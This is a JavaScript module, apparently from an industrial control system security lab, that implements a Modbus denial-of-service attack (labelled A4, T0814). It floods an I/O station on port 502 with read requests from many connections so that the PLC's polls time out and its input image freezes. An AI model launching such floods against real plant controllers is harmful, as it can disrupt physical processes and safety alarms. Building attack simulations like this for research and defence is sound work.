// a4.js - A4: Denial of Service (T0814) against the I/O station (:502). A read
// flood (FC2) from several connections saturates the station's Modbus worker, so
// the PLC's own polls time out: the input image freezes (freeze-last), sensors
// are missed, and the jam alarm can latch. The plant keeps being stepped on the
// last coils. Bounded by the caps; CI runs a short, low-connection variant.
import { runFlood } from './flood.js';
import { buildAdu, reqReadBits, FC } from '../server/modbus.js';

export const META = Object.freeze({
  id: 'A4',
  technique: 'T0814',
  name: 'Denial of Service',
  target: 'io-station',
  impact: 'poll timeouts -> frozen input image, missed sensors / jam alarm',
});

// The ADU blasted at the station: read the 15 discrete inputs (FC2).
const ADU = buildAdu(1, 1, reqReadBits(FC.READ_DISCRETE_INPUTS, 0, 15));

/** Live A4 flood of the I/O station (:502). */
export function runLive({ port, host = '127.0.0.1', durationMs = 6_000, connections = 40, burst = 4, labels = null, onProgress = null } = {}) {
  return runFlood({ port, host, durationMs, connections, burst, aduBytes: ADU, meta: META, labels, onProgress });
}
